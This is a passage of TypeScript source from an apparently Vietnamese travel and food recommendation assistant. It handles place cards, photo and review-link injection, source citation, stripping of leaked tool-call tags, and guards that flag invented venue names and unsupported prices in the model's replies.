 * path below and for `renderedFoldNames` (the photo selection), so they cannot drift.
 */
function cardFold(recs: Recommendation[], text: string): { named: Recommendation[]; picked: Recommendation[]; headers: ReturnType<typeof proseHeaders>; allNames: string[] } {
  // A [TAPPY_PLAN] body is the plan's own deliverable (its items already carry their photos inside the JSON). A venue named THERE is
  // part of the itinerary, not a pick the reply made — letting it count turned every Make Plan turn into "the reply named these places"
  // and built a decision card from the plan's data (reproduced offline, makePlanCards.test.ts). Only the prose around the block names.
  const folded = normName(text.replace(/\[TAPPY_PLAN\][\s\S]*?(?:\[\/TAPPY_PLAN\]|$)/g, ' '))
  const headers = proseHeaders(folded)
  const allNames = recs.map(r => r.entity.identity.name)
  const named = recs
    .map(r => ({ r, at: findPlaceOffset(r.entity.identity.name, folded, headers, allNames.filter(n => n !== r.entity.identity.name)) }))
    .filter(x => x.at >= 0)
    .sort((a, b) => a.at - b.at)
    .map(x => x.r)
  const seen = new Set(named)
  const fill = recs.filter(r => !seen.has(r))
  return { named, picked: [...named, ...fill].slice(0, CARDS_SHOWN), headers, allNames }
}

/**
 * The names of the cards the client RENDERS above the fold, computed the way the card itself is
 * built below (model pick aligned, `buildPlacesLiveView` capped at its item ceiling, the named
 * venues first, then the item order, `CARDS_SHOWN` of them) — `placesRenderOrder` on that view.
 *
 * 🚨 NOT `cardFold(...).picked`. Measured on the spa replay (SPA-1 t2): the reply named two
 * alternatives the engine ranked 9th and 10th; the card's item list stops at 8, so they were not on
 * screen and the fold was filled with the next items — one of them a Klook listing WITHOUT a
 * thumbnail, whose photo is the one /images call on that turn that IS seen. Selecting by the prose
 * fold would have dropped that visible photo. `undefined` when no place card renders.
 */
export function renderedFoldNames(recs: readonly Recommendation[], text: string, enginePickAuthoritative = false): string[] | undefined {
  if (!EMIT_PLACES_ANNOTATION || recs.length === 0) return undefined
  const { named } = cardFold([...recs], text)
  // Phase 3C / D7 (CONSULT_BRIEF on): the photo fold is computed exactly as the card is built, i.e. with the ENGINE Pick as card #1 and the
  // emphasis (alignEmphasisToEnginePick), so the photos fetched are the photos of the cards that render — never the venue the reply merely
  // mentioned first.
  const engine = enginePickAuthoritative ? recs.find(r => r.recommended) : undefined
  const aligned = (enginePickAuthoritative ? alignEmphasisToEnginePick(recs, named[0]?.entity.id ?? null) : alignEmphasisToModelPick(recs, named[0]?.entity.id ?? null)).recs
  const pickedIds = engine
    ? [engine.entity.id, ...named.map(r => r.entity.id).filter(id => id !== engine.entity.id)]
    : named.map(r => r.entity.id)
  const view = buildPlacesLiveView(aligned, { picked: pickedIds.slice(0, CARDS_SHOWN), shown: CARDS_SHOWN })
  if (!view) return undefined
  const nameOf = new Map(recs.map(r => [r.entity.id, r.entity.identity.name]))
  return placesRenderOrder(view).visible.map(i => nameOf.get(i.id)).filter((n): n is string => !!n)
}

/**
 * Does the recommendation already carry a VERIFIED TikTok review (an attributed, direct link to a
 * TikTok post)? When every card above the fold has one, the late TikTok lookup has nothing to add.
 */
function hasVerifiedTikTok(r: Recommendation): boolean {
  return r.entity.actions.some(a => a.kind === 'review' && a.attributed === true && typeof a.url === 'string' && isValidTikTokContentUrl(a.url))
}

/** Same, for a verified direct YouTube VIDEO. */
function hasVerifiedYouTube(r: Recommendation): boolean {
  return r.entity.actions.some(a => a.kind === 'review' && a.attributed === true && typeof a.url === 'string' && isYouTubeVideoUrl(a.url))
}

/** Place names referenced by a [TAPPY_PLAN] block's items. */
function planItemNames(fullText: string): string[] {
  const start = fullText.indexOf('[TAPPY_PLAN]')
  const end = fullText.indexOf('[/TAPPY_PLAN]')
  if (start === -1 || end === -1 || end < start) return []
  try {
    const plan = JSON.parse(fullText.slice(start + '[TAPPY_PLAN]'.length, end).trim()) as
      { days?: Array<{ items?: Array<{ name?: string }> }> }
    if (!Array.isArray(plan?.days)) return []
    return plan.days.flatMap(d => (Array.isArray(d?.items) ? d.items : []))
      .map(i => (i?.name ? normName(i.name) : ''))
      .filter(Boolean)
  } catch {
    return []
  }
}

/** The same tolerant match injectPlanPhotos uses: exact, else containment ≥4 chars. */
function namesMatch(itemKey: string, placeKey: string): boolean {
  if (itemKey === placeKey) return true
  return placeKey.length >= 4 && (itemKey.includes(placeKey) || placeKey.includes(itemKey))
}

/**
 * G3: `placement: 'v2'` = block-end insertion (MEDIA_PLACEMENT_V2); omitted ⇒ byte-identical v1.
 * `onlyMentioned` (TAPPY_ANSWER_V4): the photos / links describe only the places the answer NAMES. Without it, an answer that names none of the
 * searched places got the first three search results appended under «📸 Hình ảnh & link review» (acceptance 19/10, u24: the answer named three
 * Hồ Tây restaurants from the web, the block listed three other restaurants across Hà Nội).
 */
export interface InjectPlaceEnrichmentOptions { placement?: 'v1' | 'v2'; onlyMentioned?: boolean }

export function injectPlaceEnrichment(places: PlaceLike[], fullText: string, lang = 'vi', opts: InjectPlaceEnrichmentOptions = {}): string {
  const v2 = opts.placement === 'v2'
  // A photo is no longer a precondition for enrichment. It used to be, which
  // meant a failed photo lookup silently took the order/platform links down with
  // it — nothing about an order link needs a photo to exist (B4 finding).
  const usable = places.filter(p => p.name && (hasPhoto(p) || hasLinks(p) || hasTikTok(p)))
  // Nothing to inject — but the unvalidated-TikTok strip must still run. A place with no photo
  // and no order links used to take this early exit with the model's own tiktok.com link intact,
  // which is exactly the invention path the contract forbids.
  if (usable.length === 0) return stripUnvalidatedTikTokLinks(fullText, buildOwned(places))

  // A trip/evening plan renders as a structured [TAPPY_PLAN] JSON card whose place names live
  // INSIDE the JSON. Instead of the old trailing image block, add each matched place's photo
  // to its plan item INSIDE the JSON so TripPlanCard shows a thumbnail per item (owner request
  // 2026-07-25). Splicing markdown would corrupt the JSON, so we edit the parsed object.
  if (fullText.includes('[TAPPY_PLAN]')) return injectPlanPhotos(places, fullText)

  // System owns placement: drop the LLM's own copies of owned enrichment, then re-inject.
  const text = stripOwnedEnrichment(places, fullText)
  const decodedText = decodeSafe(text)

  // We insert into the RAW text, so name positions must be found in a normalized view that
  // stays index-aligned to it. normalizeVN strips diacritics via NFD-then-remove, so each
  // source char maps to exactly one char for precomposed input; if some exotic input ever
  // breaks that alignment, fall back to the legacy trailing block (images still show).
  const normRaw = normalizeVN(text.toLowerCase())
  if (normRaw.length !== text.length) return appendTrailingBlock(usable, places, text, decodedText, lang, opts.onlyMentioned === true)

  const textEnd = earliestMarker(text)
  // CTA_BUTTONS is a general block, not scoped to any one place — links inside it must never
  // count as "already covered" for a specific place's own dedup window.
  const dedupText = normRaw.slice(0, textEnd)
  // The LLM rewrites tool place names (shortens / respells), so match with the tiered
  // canonical→exact→segment→token matcher instead of a raw full-name indexOf — otherwise
  // unmatched places drop to the trailing "📸" block. See placeMatch.ts.
  const headers = proseHeaders(dedupText)
  const mentionOffsets = placeMentionOffsets(places, dedupText, headers)

  const rivals = places.map(p => (p.name as string) || '').filter(Boolean)
  const mentioned = usable.filter(p => findPlaceOffset(p.name as string, dedupText, headers, rivals.filter(n => n !== p.name)) !== -1)
  if (opts.onlyMentioned && mentioned.length === 0) return text
  const chosen = (mentioned.length > 0 ? mentioned : usable).slice(0, 3)

  const insertions: { offset: number; text: string; order: number }[] = []
  for (const p of chosen) {
    const ownIdx = findPlaceOffset(p.name as string, dedupText, headers, rivals.filter(n => n !== p.name))
    if (ownIdx === -1) continue
    const windowEnd = boundaryAfter(ownIdx, mentionOffsets, textEnd)
    const { lines } = placeContentLines(p, decodedText, dedupText, windowEnd)
    if (lines.length === 0) continue
    let offset: number
    if (v2) {
      // G3: the dedup window above is unchanged; the block itself lands at the end of
      // the markdown block that mentions the venue (see blockEndAfter).
      offset = blockEndAfter(text, ownIdx, textEnd)
    } else {
      // Insert at this place's block boundary. When the boundary is the NEXT place, snap back
      // to the start of that place's header line so we never split its markdown header; when
      // it's the CTA marker / end of text, insert exactly there (after this place's last line).
      offset = windowEnd
      if (windowEnd < textEnd) {
        const lineStart = text.lastIndexOf('\n', windowEnd - 1) + 1
        if (lineStart > ownIdx) offset = lineStart
      }
    }
    insertions.push({ offset, text: lines.join('\n'), order: insertions.length })
  }
  // Stripped the LLM's copies but couldn't place them positionally (names not found, etc.) —
  // re-add them as the trailing block so nothing is lost.
  if (insertions.length === 0) return appendTrailingBlock(usable, places, text, decodedText, lang)

  // Apply from the last boundary backwards so earlier offsets stay valid as we splice.
  // G3: blocks that share an offset (two venues in one paragraph) are applied in REVERSE
  // mention order, so the finished text carries them in mention order (owner rule, Q2).
  insertions.sort((a, b) => b.offset - a.offset || b.order - a.order)
  let out = text
  for (const ins of insertions) {
    const before = out.slice(0, ins.offset).replace(/\s+$/, '')
    const after = out.slice(ins.offset).replace(/^\s+/, '')
    out = before + '\n\n' + ins.text + (after ? '\n\n' + after : '')
  }
  return out
}

// Legacy fallback: one trailing "Hình ảnh & link review" block appended at the very end. Only
// used when normalized/raw offsets can't be aligned for safe in-place insertion. Kept so
// images still surface (grouped per place) even in that rare case. Only surfaces a place that
// is missing at least one IMAGE — a name+link-only entry duplicates the rich main list.
function appendTrailingBlock(usable: PlaceLike[], places: PlaceLike[], fullText: string, decodedText: string, lang = 'vi', onlyMentioned = false): string {
  const ctaIdx = decodedText.indexOf('[CTA_BUTTONS]')
  const dedupText = normalizeVN((ctaIdx === -1 ? decodedText : decodedText.slice(0, ctaIdx)).toLowerCase())
  const textEnd = dedupText.length
  const headers = proseHeaders(dedupText)
  const mentionOffsets = placeMentionOffsets(places, dedupText, headers)
  const rivals = places.map(p => (p.name as string) || '').filter(Boolean)
  const mentioned = usable.filter(p => findPlaceOffset(p.name as string, dedupText, headers, rivals.filter(n => n !== p.name)) !== -1)
  if (onlyMentioned && mentioned.length === 0) return fullText
  const chosen = (mentioned.length > 0 ? mentioned : usable).slice(0, 3)

  const parts: string[] = []
  for (const p of chosen) {
    const ownIdx = findPlaceOffset(p.name as string, dedupText, headers, rivals.filter(n => n !== p.name))
    const windowEnd = boundaryAfter(ownIdx === -1 ? 0 : ownIdx, mentionOffsets, textEnd)
    const { lines, missingPhotoCount } = placeContentLines(p, decodedText, dedupText, windowEnd)
    if (missingPhotoCount > 0) parts.push([`**${p.name}**`, ...lines].join('\n'))
  }
  if (parts.length === 0) return fullText
  const label = lang === 'vi' ? '📸 _Hình ảnh & link review:_' : '📸 _Images & review links:_'
  return fullText + '\n\n' + label + '\n\n' + parts.join('\n\n')
}

// Deterministically re-groups image/TikTok-review/order-link markdown next to the place it
// belongs to. Text streamed BEFORE the first place-search tool call (intro line, plain
// chitchat) passes through live so its typewriter reveal is preserved; only the place-list
// text that follows is buffered and re-emitted (repositioned) once the full text is known.
/**
 * @param collector Request-scoped enrichment gathered by the tools themselves
 *   (B4). Since the tool results on the wire are now slim, this is where photos
 *   and order/platform links actually come from. Omitted, the filter falls back
 *   to reading them out of the `a:` frames, which is how it worked before B4 and
 *   what the pre-B4 tests still exercise.
 */
/**
 * Tool-call scaffolding the MODEL emits into the TEXT channel by mistake.
 *
 * Observed live on two consecutive `search_products` turns that returned no
 * results: the reply ended `[CTA_BUTTONS]{…}</parameter>\n</invoke>`. These tags
 * are not ours — `invoke`/`parameter`/`function_calls`/`antml:*` appear nowhere
 * in our prompts or tool definitions (grepped) — they are the provider's own
 * tool-use syntax leaking out of the structured channel into prose.
 *
 * Two consequences, both user-visible:
 *   1. Raw XML renders in the message.
 *   2. Worse, it breaks CTA extraction. The clients' no-closing-tag fallback is
 *      END-ANCHORED (`\[CTA_BUTTONS\](\{[\s\S]*\})\s*$` in Android's
 *      ChatResponse.kt), so trailing junk stops it matching and the WHOLE CTA
 *      JSON blob is left in the visible text while the buttons never render.
 *
 * Stripped server-side rather than in each client: the defect is in what the
 * server emits, and one fix covers web, Android and iOS. This removes only
 * complete, well-formed tags from this fixed vocabulary — it never touches the
 * user-facing sentence, so it is not response rewriting.
 */
const MODEL_SCAFFOLDING_RE = /<\/?(?:antml:)?(?:invoke|parameter|function_calls|function_results)\b[^>]*>/gi

export function stripModelScaffolding(text: string): string {
  if (!text || text.indexOf('<') === -1) return text
  return text.replace(MODEL_SCAFFOLDING_RE, '').replace(/[ \t]+\n/g, '\n').trimEnd()
}

/** Grounded evidence for one turn, handed over once the reply has been emitted. */
export interface TurnEvidence {
  places: PlaceLike[]
  productRecords: EvidenceRecord[]
  productQueries: string[]
  /**
   * OUTPUT ONLY — the candidates the assistant actually NAMED in the reply the
   * user just read. Ignored when this shape is used as a pre-search seed.
   *
   * This is the ground truth for "these" in "I don't like these": the reply
   * typically names 2-3 of the ~10 candidates held in state. Rejecting all held
   * candidates threw away options the user never saw (observed: Cà Phê MVTTS
   * and Cà Phê Linh rejected while never displayed); rejecting an arbitrary
   * first-N was equally wrong in the other direction.
   */
  presentedNames?: string[]
  /** OUTPUT — the place cards above the fold, in the order the user sees them ("quán thứ hai" counts these). */
  cardOrder?: string[]
  /** OUTPUT — the reply text the user received (R14 consult state reads the stated pick). */
  replyText?: string
  /**
   * INPUT — the candidates already held in state, so a turn that presents from
   * the existing pool WITHOUT searching can still be recorded.
   *
   * Before this, "what was shown" was derived only from places a search
   * returned this turn. Once the cost work made follow-up turns reuse held
   * evidence instead of searching, those turns stopped updating the record:
   * a reuse turn named MVTTS/Orick/Van Viet, the user rejected "quán đó", and
   * the rejection landed on the three places shown two turns earlier while
   * MVTTS stayed eligible.
   */
  heldCandidates?: Array<{ candidateId: string; name: string }>
  /**
   * OUTPUT — canonical ids of the candidates this reply actually named. Ids,
   * not display names: two sellers can list the same title, and the id is the
   * project's existing identity (productId -> link -> title).
   */
  presentedIds?: string[]
  /**
   * OUTPUT — option names the reply presented that no evidence backs. Reported,
   * never acted on; see `ungroundedNamesIn`.
   */
  ungroundedNames?: string[]
}

/**
 * Which option names in this reply does no evidence back?
 *
 * MEASUREMENT ONLY — this reports, it never edits the text. The reply is the
 * model's; rewriting it here would be exactly the post-generation mutation this
 * project ruled out. What it buys is that identity fabrication stops being
 * invisible: it was found by reading one reply by hand, and without a counter
 * it would go back to being found by hand.
 *
 * Measured 2026-08-19, VI place turn: the tool returned ten real venues and the
 * reply bolded "Cà Phê Acoustic" (real), "The Workshop Coffee" (invented) and
 * "Soo Kafe" (invented) — the authoritative list was in front of it.
 *
 * A bolded run is the reply's option heading; nothing else in the format names
 * a venue. Substring matching in BOTH directions, because a reply legitimately
 * shortens "Cà Phê Acoustic" to "Acoustic".
 */
export function ungroundedNamesIn(
  text: string,
  places: PlaceLike[],
  productRecords: EvidenceRecord[],
  heldCandidates: Array<{ candidateId: string; name: string }>,
): string[] {
  if (!text) return []
  const known = [
    ...places.map(p => p.name || ''),
    ...productRecords.map(r => r.title || ''),
    ...heldCandidates.map(c => c.name),
  ]
    .map(n => normalizeVN(n.trim().toLowerCase()))
    .filter(Boolean)
  if (known.length === 0) return []   // nothing to check against; not a finding

  const out: string[] = []
  for (const m of text.matchAll(/\*\*([^*\n]{3,60})\*\*/g)) {
    // Only a bold segment PRESENTED as a venue heading is a venue claim — the gate's positive
    // shape rule (owner 2026-09-19); a bold label or a bold sentence is prose.
    const at = m.index ?? 0
    const lineEnd = text.indexOf('\n', at) === -1 ? text.length : text.indexOf('\n', at)
    const nextLine = text.slice(lineEnd + 1).split('\n').find(l => l.trim() !== '') ?? ''
    if (!isVenueHeading(m[1], text.slice(at + m[0].length, lineEnd), nextLine)) continue
    // Strip list numbering and trailing punctuation the heading carries.
    const shown = m[1].replace(/^\s*\d+[.)]\s*/, '').replace(/[:：\-–—\s]+$/, '').trim()
    if (!shown) continue
    const norm = normalizeVN(shown.toLowerCase())
    if (norm.length < 3) continue
    if (known.some(k => k.includes(norm) || norm.includes(k))) continue
    out.push(shown)
  }
  return [...new Set(out)]
}

/**
 * Wording for a TikTok result that belongs to the SEARCH, not to a place.
 *
 * "Video liên quan" rather than "Review TikTok" is the whole point: the batch search cannot show
 * which restaurant a video is about, so the label must not say it reviews one. Same `lang === 'vi'`
 * convention as the images/review-links header above.
 */
function relatedVideoLabel(lang: string): string {
  return lang === 'vi' ? 'Video liên quan trên TikTok' : 'Related video on TikTok'
}

/**
 * Copy the photos the late resolver found onto the recommendations, by name.
 *
 * The recommendations were built at tool time, before any photo existed. Matching
 * is by trimmed lowercase name because that is the only identity both sides
 * carry here; a place whose photos never resolved simply keeps none.
 */
/**
 * Attach validated, attributed TikTok reviews to the recommendations.
 *
 * 🚨 THE ACTION IS BUILT HERE, NOT RE-DERIVED FROM THE ROW. `buildPlaceEntity`
 * ran at tool time, before any TikTok lookup existed, so the entity's action list
 * cannot already contain this. Appending one `review` action carrying the
 * validated URL is the smallest change that reaches the card — `liveActions`
 * already renders `review`, and `attributed: true` is what tells the label it may
 * say "review" rather than "search".
 *
 * A name with no attributed URL is left exactly as it was: no action, no
 * placeholder. That is what "no coverage" has to look like.
 */
function withTikTokReviews(recs: Recommendation[], perPlace: Map<string, string>, platform: 'TikTok' | 'YouTube' = 'TikTok'): Recommendation[] {
  if (perPlace.size === 0) return recs
  const byName = new Map([...perPlace].map(([k, v]) => [k.trim().toLowerCase(), v]))
  /**
   * 🚨 ONE VIDEO CANNOT BE TWO VENUES' REVIEW.
   *
   * `attributeTikTok` already claims each URL for at most one place, so a
   * duplicate should be impossible — this is defence in depth against a future
   * caller that builds the map some other way. Showing the same clip under two
   * restaurants would be the cross-venue misattribution the whole attribution
   * layer exists to prevent, arriving one layer later.
   */
  const claimed = new Set<string>()
  return recs.map(r => {
    const url = byName.get(r.entity.identity.name.trim().toLowerCase())
    if (!url || claimed.has(url)) return r
    // One URL, one button — the same rule `dedupe` enforces in actions.ts.
    if (r.entity.actions.some(a => a.url === url)) return r
    claimed.add(url)
    const action = {
      kind: 'review' as const,
      urlKind: 'direct' as const,
      url,
      labelKey: 'v3.action.reviewOn',
      platform,
      priority: 0,
      attributed: true,
    }
    return {
      ...r,
      entity: {
        ...r.entity,
        actions: [...r.entity.actions, action],
        reviews: { ...r.entity.reviews, actions: [...r.entity.reviews.actions, action] },
      },
      /**
       * 🚨 BOTH LISTS, OR THE CARD NEVER SEES IT. `contextualActions` is a COPY
       * of `entity.actions` taken when the recommendation was built, and it is
       * the one `toLive` actually projects. Updating only the entity left the
       * action provably present and invisible — caught by this file's own
       * end-to-end test, which is precisely why the chain is tested end to end
       * rather than hop by hop.
       */
      contextualActions: [...r.contextualActions, action],
    }
  })
}

function withResolvedPhotos(recs: Recommendation[], resolved: PlaceLike[]): Recommendation[] {
  const byName = new Map(resolved.map(p => [(p.name || '').trim().toLowerCase(), p]))
  return recs.map(r => {
    const hit = byName.get(r.entity.identity.name.trim().toLowerCase())
    // Gate 2 N2 (R-6, proposal): an unsafe resolved photo never replaces the card's own image.
    const urls = (hit?.photo_urls?.length ? hit.photo_urls : (hit?.photo_url ? [hit.photo_url] : [])).filter(u => isSafeHttpsUrl(u))
    if (urls.length === 0) return r
    const gallery = urls.map(url => ({ url, source: 'serper_images' as const, stability: 'volatile' as const }))
    return { ...r, entity: { ...r.entity, images: { primary: gallery[0], gallery } } }
  })
}


/**
 * Phase 8 M3 — the SEVENTH markdown-from-retrieval site (retrievalArchitecture.test.ts): source citations.
 * The URL's origin is a page the agent READ this turn through the secure page fetch (security/safePageFetch.ts: every hop validated,
 * DNS pinned) and it must also be in this turn's tool frames (`allowed`); the label is the source's host, never model text; both go
 * through the sanitisers on the line that builds the link. Markers naming no such source are removed.
 */
export function citeSources(text: string, sources: ReadonlyArray<{ id: string; host: string; url: string }>, allowed: ReadonlySet<string>, lang: string): string {
  return citeSourcesDetailed(text, sources, allowed, lang).text
}

/**
 * Round 32 (CONSULTATIVE_IN_AGENT, price ↔ source): the same step, with the two things the reply's FIGURES decide when no marker survived.
 *   `fallback`     the pages the "Nguồn:" line may name instead of every page read (those whose own passages state a figure of the reply);
 *   `searchLinks`  search results whose own text states a figure no page states — shown as "Giá theo kết quả tìm kiếm của …", never as a verified page price.
 * Without `opts` the behaviour is exactly the former one.
 */
export function citeSourcesDetailed(
  text: string,
  sources: ReadonlyArray<{ id: string; host: string; url: string }>,
  allowed: ReadonlySet<string>,
  lang: string,
  opts?: { fallback?: ReadonlyArray<{ id: string; host: string; url: string }>; searchLinks?: ReadonlyArray<{ id: string; host: string; url: string }> },
): { text: string; used: boolean } {
  const eligible = (s: { url: string }) => /^https?:\/\//i.test(s.url) && allowed.has(normalizeUrl(s.url))
  const ok = new Map(sources.filter(eligible).map(s => [s.id, s]))
  const link = (s: { host: string; url: string }) => `[${escapeMarkdownLabel(s.host)}](${sanitizeUrlForMarkdown(s.url)})`
  let used = 0
  let out = text.replace(/\s?\[(S\d{1,2}(?:\s*,\s*S\d{1,2})*)\]/g, (_m, ids: string) => {
    const ls = ids.split(/\s*,\s*/).map(id => ok.get(id)).filter((s): s is { id: string; host: string; url: string } => !!s)
    if (!ls.length) return ''
    used++
    return ` (${ls.map(link).join(', ')})`
  })
  const en = /^en/i.test(lang)
  if (!used && !opts && ok.size) {
    const list = [...ok.values()].slice(0, 3).map(link).join(' · ')
    const at = out.search(/\[(?:FOLLOWUPS|TAPPY_PLAN|CTA_BUTTONS)\]/)
    const line = `${en ? 'Sources' : 'Nguồn'}: ${list}`
    out = at < 0 ? `${out.replace(/\s+$/, '')}\n\n${line}` : `${out.slice(0, at).replace(/\s+$/, '')}\n\n${line}\n\n${out.slice(at)}`
  } else if (!used && opts) {
    const pages = (opts.fallback ?? []).filter(eligible).slice(0, 3)
    const found = (opts.searchLinks ?? []).filter(eligible).slice(0, 3)
    const lines = [
      ...(pages.length ? [`${en ? 'Sources' : 'Nguồn'}: ${pages.map(link).join(' · ')}`] : []),
      ...(found.length ? [`${en ? 'Prices as listed in the search results of' : 'Giá theo kết quả tìm kiếm của'}: ${found.map(link).join(' · ')}`] : []),
    ]
    if (lines.length) {
      const at = out.search(/\[(?:FOLLOWUPS|TAPPY_PLAN|CTA_BUTTONS)\]/)
      const block = lines.join('\n\n')
      out = at < 0 ? `${out.replace(/\s+$/, '')}\n\n${block}` : `${out.slice(0, at).replace(/\s+$/, '')}\n\n${block}\n\n${out.slice(at)}`
    }
  }
  return { text: out, used: used > 0 }
}
/**
 * 16/11 (owner: real data only): the blocks the model declared, with every card point this turn's lookups do not support removed (collector.verifyPresentation = answerV4/factSense.ts), or as
 * declared when the turn has no check. A check that fails or runs past its time confirms nothing: the declared blocks go out WITHOUT their cards' points, i.e. the cards are not sent (a missing
 * card costs less than a wrong fact); blocks that carry no model fact (questions, bookings, the gallery) stay. The comparison table's cells are facts too and are checked the same way.
 */
async function verifiedPresentation(collector: EnrichmentCollector): Promise<import('@/lib/presentation/contract').Presentation | null> {
  const p = collector.presentation
  if (!p) return null
  if (!collector.verifyPresentation) return p
  const withoutCards = (): import('@/lib/presentation/contract').Presentation | null => {
    const blocks = p.blocks.filter(b => b.type !== 'profiles' && b.type !== 'compare')
    return blocks.length ? { v: p.v, blocks } : null
  }
  const timeout = new Promise<'timeout'>(r => setTimeout(() => r('timeout'), 10_000))
  const out = await Promise.race([collector.verifyPresentation(p).catch(() => 'failed' as const), timeout])
  return out === 'timeout' || out === 'failed' ? withoutCards() : out
}

export function applyPlaceEnrichmentStreamFilter(
  response: Response,
  lang = 'vi',
  collector?: EnrichmentCollector,
  resolvePhotos?: PhotoResolver,
  onEvidence?: (evidence: TurnEvidence) => Promise<void>,
  /**
   * Evidence gathered BEFORE the stream started (Task 3F-2.4 — preparation for
   * the pre-search gate; nothing calls this yet).
   *
   * Today every signal this filter needs is read out of the LLM's own frames:
   * `9:` sets bufferMode, the tool-name map and `productQueries`; `a:` fills
   * `latestPlaces` and the money guard's `productRecords`. If a search ever runs
   * server-side before generation, those frames never appear — and the failure
   * is silent: photos and order links stop being injected and the money guard
   * loses the entity list it needs to judge a price. This param is the explicit
   * substitute, deliberately the SAME `TurnEvidence` shape the filter already
   * hands back, so there is no second candidate schema.
   *
   * Purely additive: the `9:`/`a:` path below is untouched, and seeding plus
   * live frames in the same turn de-duplicate rather than double up.
   */
  seed?: TurnEvidence,
  /**
   * P0 travel guard. When the turn is travel-intent, it ALWAYS buffers and any
   * dynamic travel fact (fare/price/schedule/availability) not backed by live
   * fetched evidence is redacted before a byte reaches the client — the
   * fail-closed boundary for the flight/hotel price hallucination.
   */
  travelIntent = false,
  /** The user's own message this turn — numbers in it are never redacted. */
  userText = '',
  /**
   * A5 P0. True when this turn is about places (food/spa/venues), whether or not it retrieves
   * anything. Like `travelIntent` it forces buffering, so the fail-closed price guard sees the
   * complete prose even when the model answered from memory with NO tool call — which is exactly
   * how a fabricated menu price reached production on 5708211 ("Thường ... khoảng 30.000 -
   * 50.000đ/tô" on a follow-up that searched nothing).
   */
  placeIntent = false,
  /**
   * Finds TikTok reviews for the entities that survived admission. Optional, so
   * every existing caller and test keeps today's behaviour untouched.
   */
  resolveTikTok?: TikTokResolver,
  /** The city the search was about, passed straight into the TikTok query. */
  tiktokLocation?: string,
  /**
   * P3-F4. Text of replies ALREADY PUBLISHED in this conversation, so a URL the user was
   * legitimately shown can be repeated on a later turn that runs no tool ("cho mình xem lại link
   * đặt vé"). Sound because those URLs passed this same guard when first emitted; a malicious
   * client exfiltrating to itself already holds the data.
   */
  publishedHistory: string[] = [],
  /**
   * F-094 measurement: receives the model's RAW text — every upstream `0:` delta, before any
   * guard — once the stream ends. Only the golden harness supplies it (see goldenCapture.ts).
   */
  onRawModelText?: (raw: string) => void,
  /** Finds a YouTube VIDEO review per venue (owner 07/12). Same shape as `resolveTikTok`; optional. */
  resolveYouTube?: TikTokResolver,
): Response {
  const body = response.body
  if (!body) return response

  /**
   * Every URL the model is allowed to publish this turn: what we already showed the user, plus
   * whatever this turn's tool results contain (harvested from the raw `a:` frames below).
   */
  const allowedUrls = new Set<string>()
  const allowUrl = (u: string) => allowedUrls.add(normalizeUrl(u))
  for (const prior of publishedHistory) for (const u of extractUrls(prior)) allowUrl(u)

  const decoder = new TextDecoder()
  const encoder = new TextEncoder()
  let lineRemainder = ''
  let rawModelText = '' // F-094: what the model said, before any guard (measurement only)
  const captureRaw = (line: string) => {
    if (onRawModelText && line.startsWith('0:')) { try { rawModelText += JSON.parse(line.slice(2)) as string } catch { /* malformed */ } }
  }
  let mainText = '' // assistant text buffered AFTER a place-search tool call
  const toolNameByCallId = new Map<string, string>()
  const askByCallId = new Map<string, string>()
  const productQueries: string[] = []   // C3-B.10: what search_products was asked for
  // CONSULTATIVE_IN_AGENT trip-plan turn: the destination the plan's tool calls were made for (get_trip_data.destination, else the first place tool's
  // location) — the plan card keeps only retrieved places whose address names it (planItemGuard). Stays null when the flag is off.
  let planDestination: string | null = null
  // WS2 final: what the No-Fabrication Gate checks claims against (agent turns): raw tool results and the tools that ran.
  const gateCorpus: string[] = []
  // Round 32 (CONSULTATIVE_IN_AGENT): the search results (title + snippet + link) the tools returned this turn — the evidence a price may be tied back to (priceProvenance.ts).
  const searchRows: TextRow[] = []
  // …and the coach (bus) search results of get_transport_options alone: what a coach reply may say about operators and kinds of fare (coachFares.ts).
  const coachRows: TextRow[] = []
  // Round 42 round 3 (RANGE-27-33, rule R-B, both flags): the search results of the turn, read whatever the flag — the rows a price range must be stated by (rangeEvidence.ts).
  const rangeRows: TextRow[] = []
  // Freshness (freshness.ts): prices of tool rows by how fresh their source was; the gate keeps stale / unknown-time ones with a note.
  const agedFramePrices: Array<{ amount: number; at: string | null }> = []
  const freshFramePrices: number[] = []
  const gateTools: string[] = []
  // CONSULT_LUNA_ONE: the entity-name guard's strict model-name check (the G1 evidence binding is not integrated).
  const lunaOne = consultLunaOneEnabled() && collector?.consultative === true
  // The outbound text sanitizer applies to EVERY turn this filter serves (not only consultative ones) once the flag is on.
  const outboundSanitize = consultLunaOneEnabled()
  // CONSULT_UNWIND_S1C: without that flag, the citation part of the same sanitizer still runs on every turn (nothing else of it).
  const citeOnly = !outboundSanitize && consultUnwindS1cOn()
  const productRecords: EvidenceRecord[] = [] // C3-B.10: structured evidence, price included
  let latestPlaces: PlaceLike[] = []
  // CONSULT_ONE_BRAIN (P0-3): the route's keyword reading of the question ("a place question") does not switch the place guards or the hold on; the place TOOL the model called does.
  if (collector?.oneBrain === true) placeIntent = false
  let bufferMode = false
  /** Live VND fares fetched by get_flight_prices this turn. Empty ⇒ every travel
   *  price the model states is unverifiable and gets redacted by the travel guard. */
  const travelFares: number[] = []
  /** C1: clock times the fetched transport rows state — the only times the prose may assert. */
  const travelTimes = new Set<string>()
  /** VND amounts that appeared in food/spa price snippets (search_places). A stated
   *  price must trace to one of these (A5); a number in no snippet is fabricated. */
  const snippetPrices: number[] = []
  /** Wave 3 (W4): the results the exact calculator returned this turn (empty unless CONSULT_DETERMINISTIC_MATH put `calculate` in the tool set), and the numbers every OTHER tool result of the turn stated (the grounding of a calculator input). */
  const calcResults: unknown[] = []
  const groundNums: number[] = []
  /** Wave 3 (W1): the amounts the pages `read_page` opened this turn state (empty unless CONSULT_RESEARCH_LOOP put `read_page` in the tool set). */
  const pageNums: number[] = []
  /** Wave 3 (W1): the text of those pages - the evidence an opening-hours claim may trace to, like a place row's own hours. */
  const pageEvidenceTexts: string[] = []
  /** Wave 3 (W1): amounts per page host, and the place each host is the website of: an amount on the venue's OWN site is evidence for that venue's entity-scoped price. */
  const pageFiguresByHost = new Map<string, number[]>()
  const placeSiteHosts = new Map<string, string>()
  const hostOfUrl = (u: unknown): string => { try { return typeof u === 'string' ? new URL(u).hostname.toLowerCase().replace(/^www\./, '') : '' } catch { return '' } }
  /**
   * The same prices, but keyed by the place each snippet actually NAMED.
   *
   * 🚨 `snippetPrices` alone cannot tell an area price from a restaurant price,
   * which is how "Danh sách quán bún bò Quận 1" became one restaurant's menu
   * price. `searchPlaces` stamps `evidence_scope` per snippet; this carries it
   * to the guard instead of flattening it away.
   */
